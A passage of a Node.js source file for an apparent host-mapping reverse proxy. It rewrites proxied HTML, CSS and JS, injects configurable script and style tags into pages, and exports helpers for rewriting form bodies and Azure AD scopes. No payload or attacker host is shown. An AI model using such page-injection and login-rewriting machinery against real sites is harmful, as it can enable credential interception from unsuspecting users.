        if (tag === 'head') this.write(`<base href="${escapeAttr(this.baseHref)}">`);
        this.injectedBase = true;
      }
    }

    if (this.injectCss && !this.injectedCss && tag === 'head') {
      this.write(`<style data-sable="1">${this.injectCss}</style>`);
      this.injectedCss = true;
    }

    if (tag === 'svg' || tag === 'math') this.foreignDepth++;
    this.stack.push(tag);

    if (tag === 'script' || tag === 'style') this.rawtext = { tag, type: typeAttr };
    if (tag === 'noscript') {
      this.noscriptDepth++;
      this.noscriptBuf = '';
    }
  }

  endTag(tok) {
    const tag = tok.tagName.toLowerCase();

    if (tag === 'noscript' && this.noscriptDepth > 0) {
      this.noscriptDepth--;
      const inner = this.rewriteFragment(this.noscriptBuf);
      this.noscriptBuf = '';
      this.write(inner);
    }

    if (this.rawtext && this.rawtext.tag === tag) this.rawtext = null;

    // Inject before the closing body tag so the script sits inside <body> and
    // runs after the page's own inline scripts.
    if (tag === 'body') this.maybeInjectJs();

    if (!VOID.has(tag)) this.write(`</${tag}>`);

    if (tag === 'svg' || tag === 'math') this.foreignDepth = Math.max(0, this.foreignDepth - 1);

    const idx = this.stack.lastIndexOf(tag);
    if (idx > -1) this.stack.length = idx;

    if (!this.sawBody && tag === 'html') this.maybeInjectJs();
    if (tag === 'head' && this.injectCss && !this.injectedCss) {
      this.write(`<style data-sable="1">${this.injectCss}</style>`);
      this.injectedCss = true;
    }
  }

  text(tok) {
    if (this.noscriptDepth > 0) {
      this.noscriptBuf += tok.text;
      return;
    }

    if (this.rawtext) {
      if (this.rawtext.tag === 'style') {
        this.write(this.policy.rewrite_css ? this.rewriteCssText(tok.text) : tok.text);
        this.stats.jsRewrites++;
        return;
      }
      const jsLike = !this.rawtext.type ||
        /javascript|ecmascript|module|json|ld\+json/.test(this.rawtext.type);
      if (jsLike && this.policy.rewrite_js) {
        this.write(this.rewriteJsText(tok.text));
        this.stats.jsRewrites++;
      } else {
        this.write(tok.text);
      }
      return;
    }

    this.write(escapeText(tok.text));
  }

  comment(tok) {
    if (this.noscriptDepth > 0) {
      this.noscriptBuf += `<!--${tok.text}-->`;
      return;
    }
    this.write(`<!--${tok.text}-->`);
  }

  finish() {
    this.maybeInjectJs();
    if (!this.injectedCss && this.injectCss) {
      this.write(`<style data-sable="1">${this.injectCss}</style>`);
      this.injectedCss = true;
    }
  }

  maybeInjectJs() {
    if (this.injectedJs || !this.injectJs) return;
    this.injectedJs = true;
    const nonce = this.injectNonce ? ` nonce="${this.injectNonce}"` : '';
    this.write(`<script data-sable="1"${nonce}>${this.injectJs}</script>`);
  }

  injectJsEligible(value) {
    return typeof value === 'string' && value.length > 0;
  }

  rewriteJsText(text) {
    if (typeof text !== 'string' || !text) return text;
    return this.replaceHosts(text);
  }

  rewriteCssText(text) {
    if (typeof text !== 'string' || !text) return text;
    let out = this.replaceHosts(text);
    out = out.replace(/url\(\s*(['"]?)([^'")]+)\1\s*\)/gi, (m, q, url) => {
      const rewritten = rewriteUrl(url, this.map, this.baseHref);
      return `url(${q}${rewritten}${q})`;
    });
    return out;
  }

  // noscript content is raw text to the tokenizer but HTML to the browser, so
  // it gets a second pass. Bounded by the size of the noscript block.
  rewriteFragment(html) {
    if (!html) return html;
    const sub = new HtmlRewriter({
      hostMap: this.map,
      policy: this.policy,
      baseHref: this.baseHref,
      injectJs: '',
      injectCss: ''
    });
    const chunks = [];
    sub.sink = (s) => chunks.push(s);
    const parser = new SAX({ sourceCodeLocationInfo: false });
    parser.on('doctype', (t) => sub.doctype(t));
    parser.on('startTag', (t) => sub.startTag(t));
    parser.on('endTag', (t) => sub.endTag(t));
    parser.on('text', (t) => sub.text(t));
    parser.on('comment', (t) => sub.comment(t));
    parser.end(html);
    sub.finish();
    return chunks.join('');
  }
}

// ---------------------------------------------------------------------------
// Stream wrapper
// ---------------------------------------------------------------------------

class RewriterStream extends Transform {
  constructor(options = {}) {
    super({ encoding: null });
    this.core = new HtmlRewriter(Object.assign({}, options, {
      sink: (s) => {
        if (!this.push(Buffer.from(s, 'utf8'))) this.blocked = true;
      }
    }));
    this.decoder = new StringDecoder('utf8');
    this.parser = new SAX({ sourceCodeLocationInfo: false });
    this.parser.on('doctype', (t) => this.core.doctype(t));
    this.parser.on('startTag', (t) => this.core.startTag(t));
    this.parser.on('endTag', (t) => this.core.endTag(t));
    this.parser.on('text', (t) => this.core.text(t));
    this.parser.on('comment', (t) => this.core.comment(t));
    this.blocked = false;
    this.pendingCb = null;
  }

  _transform(chunk, enc, cb) {
    this.blocked = false;
    this.pendingCb = cb;
    const str = Buffer.isBuffer(chunk) ? this.decoder.write(chunk) : String(chunk);
    try {
      this.parser.write(str);
    } catch (err) {
      this.pendingCb = null;
      return cb(err);
    }
    if (!this.blocked && this.pendingCb) {
      const done = this.pendingCb;
      this.pendingCb = null;
      done();
    }
  }

  _flush(cb) {
    try {
      const tail = this.decoder.end();
      if (tail) this.parser.write(tail);
      this.parser.end('');
      this.core.finish();
    } catch (err) {
      return cb(err);
    }
    cb();
  }

  _read(size) {
    const cb = this.pendingCb;
    if (cb) {
      this.pendingCb = null;
      this.blocked = false;
      cb();
    }
    super._read(size);
  }
}

// ---------------------------------------------------------------------------
// Synchronous helpers
// ---------------------------------------------------------------------------

function rewriteHtml(html, options = {}) {
  const chunks = [];
  const core = new HtmlRewriter(Object.assign({}, options, { sink: (s) => chunks.push(s) }));
  const parser = new SAX({ sourceCodeLocationInfo: false });
  parser.on('doctype', (t) => core.doctype(t));
  parser.on('startTag', (t) => core.startTag(t));
  parser.on('endTag', (t) => core.endTag(t));
  parser.on('text', (t) => core.text(t));
  parser.on('comment', (t) => core.comment(t));
  parser.end(html);
  core.finish();
  return chunks.join('');
}

function streamHtml(options = {}) {
  return new RewriterStream(options);
}

module.exports = {
  HtmlRewriter,
  RewriterStream,
  rewriteHtml,
  streamHtml,
  rewriteUrl,
  rewriteSrcset,
  rewriteMetaRefresh,
  rewriteMetaHost,
  fixFlightRows,
  fixRscFlightHtml,
  buildHostMap,
  buildTextReplacer,
  mapHost,
  rewriteRequestQuery,
  rewriteFormBody,
  rewriteAadScope,
  unmapScopeValue,
  unmapUrl,
  unmapHostsInText,
  escapeText,
  escapeAttr,
  VOID,
  URL_ATTRS
};
